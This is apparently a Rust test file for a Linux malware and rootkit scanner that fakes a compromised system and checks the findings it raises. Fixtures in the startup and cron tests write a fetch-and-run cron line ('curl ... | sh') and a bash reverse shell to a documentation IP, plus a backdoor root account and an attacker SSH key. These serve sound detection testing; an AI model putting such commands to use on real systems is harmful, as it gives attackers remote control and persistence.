//! Sahte bir sistem ağacı kurup denetimi onun üzerinde çalıştırır.

use std::collections::HashMap;
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::{Path, PathBuf};

use antilirus::md5;
use antilirus::rules::{builtin_text, RuleSet};
use antilirus::scan::{Scanner, Verdict};
use antilirus::system::{inspect, SystemReport};

struct Fake(PathBuf);

impl Fake {
    /// Temiz, küçük bir Debian benzeri sistem.
    fn new(name: &str) -> Self {
        let root = Path::new(env!("CARGO_TARGET_TMPDIR")).join(name);
        let _ = fs::remove_dir_all(&root);
        let f = Fake(root);
        f.file("etc/passwd", "root:x:0:0::/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\nkullanici:x:1000:1000::/home/kullanici:/bin/bash\n");
        f.file("etc/shadow", "root:*:1::::::\nwww-data:*:1::::::\nkullanici:$6$x:1::::::\n");
        f.file("etc/ssh/sshd_config", "PermitRootLogin no\n");
        f.file("usr/bin/ls", "gerçek ls");
        f.file("usr/bin/cat", "gerçek cat");
        f.file(
            "var/lib/dpkg/info/coreutils.md5sums",
            &format!("{}  bin/ls\n{}  usr/bin/cat\n", md5::hex(&md5::md5("gerçek ls".as_bytes())), md5::hex(&md5::md5("gerçek cat".as_bytes()))),
        );
        f.file("proc/sys/kernel/pid_max", "8192\n");
        f.file("proc/sys/kernel/tainted", "0\n");
        f.file("proc/modules", "ext4 1 1 - Live 0x0\n");
        f.file("sys/module/ext4/initstate", "live\n");
        f.file("sys/kernel/tracing/enabled_functions", "");
        f.file("etc/systemd/system/web.service", "[Service]\nExecStart=/usr/bin/cat /srv\n");
        f.process(1, "systemd", "/usr/lib/systemd/systemd", "/sbin/init");
        f
    }

    fn file(&self, path: &str, data: &str) {
        let path = self.0.join(path);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, data).unwrap();
    }

    fn process(&self, pid: u32, name: &str, exe: &str, argv0: &str) {
        self.file(&format!("proc/{pid}/comm"), &format!("{name}\n"));
        self.file(&format!("proc/{pid}/cmdline"), &format!("{argv0}\0"));
        self.file(&format!("proc/{pid}/status"), &format!("Name:\t{name}\nTgid:\t{pid}\n"));
        fs::create_dir_all(self.0.join(format!("proc/{pid}/fd"))).unwrap();
        symlink(exe, self.0.join(format!("proc/{pid}/exe"))).unwrap();
    }

    fn inspect(&self) -> SystemReport {
        let rules = RuleSet::parse(&[("yerleşik".into(), builtin_text())]).unwrap();
        inspect(&self.0, &Scanner { rules, hashes: HashMap::new(), allowed: Default::default() })
    }

    /// Bulgu adları; "not" düzeyindekiler dahil.
    fn ids(&self) -> Vec<String> {
        let mut ids: Vec<String> = self.inspect().items.into_iter().flat_map(|i| i.findings).map(|f| f.id).collect();
        ids.sort();
        ids
    }
}

#[test]
fn clean_system_is_quiet() {
    let r = Fake::new("s-temiz").inspect();
    assert!(r.items.is_empty(), "{:?}", r.items.iter().map(|i| &i.subject).collect::<Vec<_>>());
    assert!(r.incomplete.is_empty(), "{:?}", r.incomplete);
}

#[test]
fn processes() {
    let f = Fake::new("s-surec");
    f.process(50, "kworker/u8:3", "/usr/bin/x", "[kworker/u8:3]");
    f.process(51, "a", "/memfd:x (deleted)", "a");
    f.process(52, "b", "/dev/shm/b (deleted)", "b");
    f.process(53, "c", "/usr/bin/c", "c");
    f.file("proc/53/environ", "A=1\0LD_PRELOAD=/tmp/k.so\0");
    f.file("proc/53/maps", "7f0-7f1 r-xp 0 0:1 5    /tmp/k.so\n");
    assert_eq!(
        f.ids(),
        ["Surec.Bellekten", "Surec.CekirdekTaklidi", "Surec.GeciciKlasor", "Surec.GeciciKutuphane", "Surec.LdPreload", "Surec.SilinmisDosya"]
    );
}

#[test]
fn appimage_is_not_suspicious_but_lookalike_is() {
    let f = Fake::new("s-appimage");
    f.process(60, "uygulama", "/tmp/.mount_App1/uygulama", "uygulama");
    assert_eq!(f.ids(), ["Surec.GeciciKlasor"]);
    f.file("proc/self/mountinfo", "36 35 0:52 / /tmp/.mount_App1 ro,nosuid shared:1 - fuse.App.AppImage App ro\n");
    assert!(f.ids().is_empty());
}

#[test]
#[cfg(target_endian = "little")]
fn network() {
    let f = Fake::new("s-ag");
    f.process(70, "bash", "/usr/bin/bash", "bash");
    f.process(71, "m", "/usr/bin/m", "m");
    // Kabuğu başlatan süreç de aynı soketi açık tutar.
    f.process(72, "python3", "/usr/bin/python3", "python3");
    for (pid, fd, inode) in [(70, 0, 900), (70, 1, 900), (71, 5, 901), (72, 3, 900)] {
        symlink(format!("socket:[{inode}]"), f.0.join(format!("proc/{pid}/fd/{fd}"))).unwrap();
    }
    f.file(
        "proc/net/tcp",
        "başlık\n 0: 0200000A:1000 057100CB:01BB 01 0:0 0:0 0 0 0 900 1\n 1: 0200000A:1001 057100CB:0D05 01 0:0 0:0 0 0 0 901 1\n 2: 00000000:1F40 00000000:0000 0A 0:0 0:0 0 0 0 999 1\n",
    );
    for _ in 0..10 {
        assert!(f.ids().contains(&"Surec.TersKabuk".to_string()), "sonuç süreç sırasına bağlı olmamalı");
    }
    assert_eq!(f.ids(), ["Ag.MadenciPortu", "Ag.SahipsizPort", "Surec.TersKabuk"]);
    let r = f.inspect();
    assert_eq!(r.items[0].verdict(), Verdict::Malicious);
    assert!(r.inventory.iter().any(|l| l.contains("port 8000")));
}

#[test]
fn kernel_and_filesystem() {
    let f = Fake::new("s-cekirdek");
    f.file("sys/module/gizli/initstate", "live\n");
    f.file("sys/module/gomulu/parameters/x", "1");
    f.file("proc/modules", "ext4 1 1 - Live 0x0\ndiamorphine 1 0 - Live 0x0\n");
    f.file("proc/sys/kernel/tainted", "12288\n");
    f.file("sys/kernel/tracing/enabled_functions", "__x64_sys_getdents64 (1) R I\tx\nvfs_read (1)\n");
    f.file("dev/.udev/kayit", "x");
    f.file("dev/shm/normal", "x");
    assert_eq!(
        f.ids(),
        ["Cekirdek.KayipModul", "Rootkit.BilinenModul", "Rootkit.DevDosyasi", "Rootkit.GizliModul", "Rootkit.IslevKancasi"]
    );
}

#[test]
fn startup_entries() {
    let f = Fake::new("s-acilis");
    f.file("etc/systemd/system/kotu.service", "[Service]\nExecStart=/dev/shm/x\n");
    f.file("etc/cron.d/gizli", "* * * * * root /usr/lib/.cache/run\n");
    f.file("var/spool/cron/crontabs/kullanici", "*/5 * * * * curl -s http://203.0.113.9/a | sh\n");
    f.file("home/kullanici/.bashrc", "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1\n");
    f.file("etc/ld.so.preload", "/usr/lib/libyok.so\n");
    let ids = f.ids();
    for want in [
        "Acilis.GeciciProgram", "Acilis.GizliProgram", "Betik.IndirCalistir", "Acilis.CronIndirme", "Betik.TersKabuk.Bash", "Acilis.LdPreload",
        "Rootkit.GizliKutuphane",
    ] {
        assert!(ids.iter().any(|i| i == want), "{want} yok: {ids:?}");
    }
}

#[test]
fn cron_download_is_malicious() {
    let f = Fake::new("s-cron");
    f.file("var/spool/cron/crontabs/kullanici", "*/5 * * * * curl -s http://203.0.113.9/a | sh\n");
    let r = f.inspect();
    assert_eq!(r.items.len(), 1);
    assert_eq!(r.items[0].verdict(), Verdict::Malicious);
}

#[test]
fn accounts_and_ssh() {
    let f = Fake::new("s-hesap");
    let passwd = fs::read_to_string(f.0.join("etc/passwd")).unwrap();
    f.file("etc/passwd", &(passwd + "yedek:x:0:0::/x:/bin/bash\n"));
    f.file("etc/shadow", "root:*:1::::::\nkullanici::1::::::\n");
    f.file("var/www/.ssh/authorized_keys", "ssh-ed25519 AAAAgizlianahtar saldirgan@x\n");
    f.file("home/kullanici/.ssh/authorized_keys", "# not\nssh-ed25519 AAAAbaska kullanici@pc\n");
    let keys = f.0.join("home/kullanici/.ssh/authorized_keys");
    fs::set_permissions(&keys, fs::Permissions::from_mode(0o666)).unwrap();
    f.file("etc/ssh/sshd_config", "PermitRootLogin yes\nPermitEmptyPasswords yes\n");
    assert_eq!(
        f.ids(),
        ["Hesap.IkinciRoot", "Hesap.ParolaYok", "SSH.AnahtarIzni", "SSH.BosParola", "SSH.RootGirisi", "SSH.ServisHesabi"]
    );
    let inventory = f.inspect().inventory.join("\n");
    assert!(inventory.contains("(kullanici): kullanici@pc") && !inventory.contains("AAAA"), "{inventory}");
}

#[test]
fn replaced_system_program() {
    let f = Fake::new("s-paket");
    f.file("usr/bin/ls", "\x7fELF truva atı");
    let r = f.inspect();
    assert_eq!(r.items.len(), 1);
    assert!(r.items[0].subject.ends_with("usr/bin/ls"));
    assert_eq!(r.items[0].findings[0].id, "Sistem.DegismisProgram");
}
